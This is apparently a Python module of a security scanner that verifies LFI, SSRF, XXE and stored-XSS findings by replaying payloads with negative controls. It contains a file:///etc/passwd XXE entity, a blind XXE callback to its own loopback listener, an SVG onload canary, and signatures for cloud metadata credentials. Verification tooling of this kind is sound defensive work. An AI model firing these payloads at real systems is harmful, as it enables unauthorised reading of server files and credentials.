"""
File/SSRF/XXE/stored-XSS validators — proof-based verification for
candidate families that previously had no validator and could never
reach VERIFIED (LFI, SSRF, XXE, stored XSS).

Every validator replays with negative controls:
  - LFI: traversal payload signature present, benign original and a
    same-depth nonexistent-file control both signature-free.
  - SSRF: file:// passwd signature / IMDS signatures present,
    benign original and invalid-URL control signature-free.
  - XXE: VERIFIED only on external-entity evidence (file content
    reflected, or an out-of-band hit on a loopback listener the
    validator owns). Internal-entity expansion alone stays
    POSSIBLE: hardened parsers often expand internal entities
    while blocking external ones, so it is not proof.
  - Stored XSS: fresh unique canary absent from the render page
    before submission, present unencoded in an executable context
    on the bare render page after submission.
"""
from __future__ import annotations

import http.server
import re
import secrets
import threading
import urllib.parse
from typing import Any, Dict, List, Optional, Tuple

from ..models import Finding
from .base import BaseValidator, HTTPResponse


def build_xml_body(elements: List[str], field_value: str,
                   doctype: str = "") -> str:
    """XML document from mined element names; value in first leaf."""
    elems = [e for e in (elements or []) if re.fullmatch(
        r"[A-Za-z_][A-Za-z0-9_.\-]*", e or "")]
    if not elems:
        elems = ["root", "name"]
    root, leaves = elems[0], elems[1:] or ["name"]
    inner = "".join(
        f"<{leaf}>{field_value if i == 0 else 'wr'}</{leaf}>"
        for i, leaf in enumerate(leaves))
    return (f'<?xml version="1.0"?>{doctype}'
            f"<{root}>{inner}</{root}>")


class _ReplayMixin:
    """Dispatch a finding's parameter with a replacement value."""

    def _replay(self, finding: Finding, value: str,
                allow_redirects: bool = True) -> Tuple[str, HTTPResponse]:
        meta = finding.metadata if isinstance(
            getattr(finding, "metadata", None), dict) else {}
        target_url = finding.url or meta.get("url", "")
        param = str(meta.get("parameter") or meta.get("param") or "")
        method = str(meta.get("method", "GET") or "GET").upper()
        ctype = str(meta.get("content_type", "") or "").lower()
        all_params = dict(meta.get("all_params") or {})
        parsed = urllib.parse.urlparse(target_url)
        base = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"
        if method == "POST":
            data = dict(all_params)
            if param:
                data[param] = value
            if ctype == "json":
                import json as _json
                return base, self.send_request(
                    base, method="POST",
                    headers={"Content-Type": "application/json"},
                    data=_json.dumps(data),
                    allow_redirects=allow_redirects)
            return base, self.send_request(
                base, method="POST", data=data,
                allow_redirects=allow_redirects)
        params = {k: v[0] if v else "" for k, v in
                  urllib.parse.parse_qs(
                      parsed.query, keep_blank_values=True).items()}
        params.update({k: str(v) for k, v in all_params.items()})
        if param:
            params[param] = value
        url = base + "?" + urllib.parse.urlencode(params)
        return url, self.send_request(
            url, method="GET", allow_redirects=allow_redirects)


class LFIValidator(_ReplayMixin, BaseValidator):
    name = "lfi"

    def can_validate(self, finding: Finding) -> bool:
        meta = finding.metadata if isinstance(
            getattr(finding, "metadata", None), dict) else {}
        vuln_type = str(meta.get("vuln_type", "") or "").lower()
        title = (finding.title or "").lower()
        return ("local file inclusion" in vuln_type
                or "path traversal" in vuln_type
                or title.startswith("lfi:"))

    def validate(self, finding: Finding) -> Finding:
        meta = finding.metadata if isinstance(
            getattr(finding, "metadata", None), dict) else {}
        payload = str(meta.get("payload") or "")
        signature = str(meta.get("file_read") or "")
        original = str(meta.get("original") or "wrcontrol123")
        if not payload or not signature:
            finding.confidence = "POSSIBLE"
            finding.metadata["validation_note"] = (
                "LFI candidate lacks payload/signature for replay.")
            return finding
        # Same-depth nonexistent-file control: proves the signature
        # comes from the traversed file, not a static page element.
        depth = payload.count("../")
        control_value = "../" * max(depth, 1) + "wr-nonexistent-zz9.txt"
        _u, benign = self._replay(finding, original)
        _u, control = self._replay(finding, control_value)
        url, probe = self._replay(finding, payload)
        if (signature in probe.body
                and signature not in benign.body
                and signature not in control.body):
            idx = probe.body.find(signature)
            snippet = probe.body[max(0, idx - 120):
                                 idx + len(signature) + 200]
            self.package_proof(
                finding=finding,
                request_info={"method": meta.get("method", "GET"),
                              "url": url,
                              "parameter": meta.get("parameter", ""),
                              "payload": payload,
                              "verification_type":
                                  "traversal_signature_differential"},
                response_info={"status": probe.status,
                               "body_hash": probe.body_hash,
                               "body_snippet": snippet,
                               "headers": dict(probe.raw_headers or {})},
                observed_delta=(
                    f"Traversal payload {payload!r} returned signature "
                    f"{signature!r}; benign original {original!r} and "
                    f"nonexistent-file control {control_value!r} did not."),
                evidence_quote=signature,
            )
            return finding
        finding.confidence = "POSSIBLE"
        finding.metadata["validation_note"] = (
            "LFI replay did not reproduce a clean signature "
            "differential (probe/benign/control).")
        return finding


_SSRF_SIGNATURES = ("root:x:0:0:", "ami-id", "instance-id",
                    "security-credentials", "azenvironment",
                    "service-accounts/default")


class SSRFValidator(_ReplayMixin, BaseValidator):
    name = "ssrf"

    def can_validate(self, finding: Finding) -> bool:
        meta = finding.metadata if isinstance(
            getattr(finding, "metadata", None), dict) else {}
        vuln_type = str(meta.get("vuln_type", "") or "").lower()
        title = (finding.title or "").lower()
        return ("server-side request forgery" in vuln_type
                or title.startswith("ssrf:"))

    def validate(self, finding: Finding) -> Finding:
        meta = finding.metadata if isinstance(
            getattr(finding, "metadata", None), dict) else {}
        payload = str(meta.get("payload") or "")
        original = str(meta.get("original") or "wrcontrol123")
        if not payload:
            finding.confidence = "POSSIBLE"
            finding.metadata["validation_note"] = (
                "SSRF candidate lacks payload for replay.")
            return finding
        _u, benign = self._replay(finding, original)
        _u, control = self._replay(
            finding, "http://wr-nonexistent-zz9.invalid/")
        url, probe = self._replay(finding, payload)
        # Strip echoed payload so reflection is not mistaken for fetch.
        stripped = probe.body.replace(payload, "").replace(
            urllib.parse.quote(payload, safe=""), "")
        found = [sig for sig in _SSRF_SIGNATURES
                 if sig in stripped
                 and sig not in benign.body
                 and sig not in control.body]
        if found:
            sig = found[0]
            idx = probe.body.find(sig)
            snippet = probe.body[max(0, idx - 120):idx + len(sig) + 200]
            self.package_proof(
                finding=finding,
                request_info={"method": meta.get("method", "GET"),
                              "url": url,
                              "parameter": meta.get("parameter", ""),
                              "payload": payload,
                              "verification_type":
                                  "ssrf_signature_differential"},
                response_info={"status": probe.status,
                               "body_hash": probe.body_hash,
                               "body_snippet": snippet,
                               "headers": dict(probe.raw_headers or {})},
                observed_delta=(
                    f"SSRF payload {payload!r} returned signature "
                    f"{sig!r}; benign original and invalid-URL control "
                    f"did not."),
                evidence_quote=sig,
            )
            return finding
        finding.confidence = "POSSIBLE"
        finding.metadata["validation_note"] = (
            "SSRF replay did not reproduce a clean signature "
            "differential (probe/benign/control).")
        return finding


class XXEValidator(BaseValidator):
    name = "xxe"

    def can_validate(self, finding: Finding) -> bool:
        meta = finding.metadata if isinstance(
            getattr(finding, "metadata", None), dict) else {}
        vuln_type = str(meta.get("vuln_type", "") or "").lower()
        title = (finding.title or "").lower()
        return "xxe" in vuln_type or "xml external" in vuln_type \
            or title.startswith("xxe:")

    def validate(self, finding: Finding) -> Finding:
        meta = finding.metadata if isinstance(
            getattr(finding, "metadata", None), dict) else {}
        target_url = finding.url or meta.get("url", "")
        elements = list(meta.get("xml_elements") or [])
        if not target_url:
            finding.confidence = "POSSIBLE"
            return finding
        headers = {"Content-Type": "application/xml"}

        def _post(body: str) -> HTTPResponse:
            return self.send_request(
                target_url, method="POST", headers=headers, data=body,
                timeout=8)

        benign = _post(build_xml_body(elements, "wrbenign123"))
        # External file entity: reflected passwd content is proof.
        root = (elements or ["root"])[0]
        ext = _post(build_xml_body(
            elements, "&wrxxe;",
            doctype=f'<!DOCTYPE {root} '
                    f'[<!ENTITY wrxxe SYSTEM "file:///etc/passwd">]>'))
        if "root:x:0:0:" in ext.body and \
                "root:x:0:0:" not in benign.body:
            idx = ext.body.find("root:x:0:0:")
            self.package_proof(
                finding=finding,
                request_info={"method": "POST", "url": target_url,
                              "verification_type":
                                  "xxe_external_file_entity"},
                response_info={
                    "status": ext.status, "body_hash": ext.body_hash,
                    "body_snippet": ext.body[max(0, idx - 120):
                                             idx + 220],
                    "headers": dict(ext.raw_headers or {})},
                observed_delta=(
                    "External file entity file:///etc/passwd resolved "
                    "into the response; benign XML control carried no "
                    "passwd signature."),
                evidence_quote="root:x:0:0:",
            )
            return finding

        # Blind XXE: out-of-band hit on a loopback listener we own.
        # Only meaningful when the target can reach this host
        # (loopback labs); no hit is inconclusive, never proof.
        host = (urllib.parse.urlparse(target_url).hostname or "").lower()
        if host in ("127.0.0.1", "localhost", "::1") \
                or host.startswith("127."):
            token = secrets.token_hex(6)
            hits: List[str] = []

            class _Handler(http.server.BaseHTTPRequestHandler):
                def do_GET(self):
                    hits.append(self.path)
                    self.send_response(200)
                    self.end_headers()
                    self.wfile.write(b"wrxxe")

                def log_message(self, *a):
                    pass

            try:
                server = http.server.ThreadingHTTPServer(
                    ("127.0.0.1", 0), _Handler)
            except OSError:
                server = None
            if server is not None:
                port = server.server_address[1]
                thread = threading.Thread(
                    target=server.serve_forever, daemon=True)
                thread.start()
                try:
                    _post(build_xml_body(
                        elements, "&wrxxe;",
                        doctype=(
                            f'<!DOCTYPE {root} [<!ENTITY wrxxe SYSTEM '
                            f'"http://127.0.0.1:{port}/{token}">]>')))
                finally:
                    server.shutdown()
                if any(token in h for h in hits):
                    self.package_proof(
                        finding=finding,
                        request_info={
                            "method": "POST", "url": target_url,
                            "verification_type": "xxe_blind_oob"},
                        response_info={"status": benign.status,
                                       "body_hash": benign.body_hash},
                        observed_delta=(
                            "Blind XXE: parser fetched the external "
                            f"entity URL carrying token {token} from "
                            "the validator-owned loopback listener."),
                    )
                    return finding
        finding.confidence = "POSSIBLE"
        finding.metadata["validation_note"] = (
            "XXE external-entity evidence not reproduced (internal "
            "expansion alone is not proof; hardened parsers expand "
            "internal entities while blocking external ones).")
        return finding


class StoredXSSValidator(_ReplayMixin, BaseValidator):
    name = "stored_xss"

    def can_validate(self, finding: Finding) -> bool:
        meta = finding.metadata if isinstance(
            getattr(finding, "metadata", None), dict) else {}
        vuln_type = str(meta.get("vuln_type", "") or "").lower()
        title = (finding.title or "").lower()
        return bool(meta.get("stored_xss")) \
            or "stored xss" in vuln_type \
            or title.startswith("stored xss")

    def validate(self, finding: Finding) -> Finding:
        meta = finding.metadata if isinstance(
            getattr(finding, "metadata", None), dict) else {}
        render_url = str(meta.get("render_url") or finding.url or "")
        submit_url = str(meta.get("submit_url") or render_url)
        param = str(meta.get("parameter") or "")
        if not render_url or not submit_url or not param:
            finding.confidence = "POSSIBLE"
            finding.metadata["validation_note"] = (
                "Stored-XSS candidate lacks submit/render/parameter.")
            return finding
        canary = f"wrsxss{secrets.token_hex(6)}"
        payload = f"<svg onload={canary}>"
        before = self.send_request(render_url, method="GET")
        if canary in before.body:
            finding.confidence = "POSSIBLE"
            return finding
        # Submit the fresh canary through the recorded input.
        submit_finding = Finding(
            severity=finding.severity, category="vulns",
            title=finding.title, description="", evidence="",
            url=submit_url, confidence="LIKELY",
            metadata=dict(meta))
        self._replay(submit_finding, payload)
        after = self.send_request(render_url, method="GET")
        if payload in after.body:
            idx = after.body.find(payload)
            snippet = after.body[max(0, idx - 120):
                                 idx + len(payload) + 200]
            self.package_proof(
                finding=finding,
                request_info={"method": meta.get("method", "GET"),
                              "url": submit_url, "parameter": param,
                              "payload": payload,
                              "verification_type":
                                  "stored_xss_fresh_canary"},
                response_info={"status": after.status,
                               "body_hash": after.body_hash,
                               "body_snippet": snippet,
                               "headers": dict(after.raw_headers or {})},
                observed_delta=(
                    f"Fresh canary payload submitted via '{param}' was "
                    f"absent from {render_url} before submission and "
                    f"present unencoded on the bare render page after."),
                evidence_quote=payload,
            )
            return finding
        finding.confidence = "POSSIBLE"
        finding.metadata["validation_note"] = (
            "Stored-XSS fresh-canary differential did not reproduce "
            "(canary absent or encoded on bare render page).")
        return finding
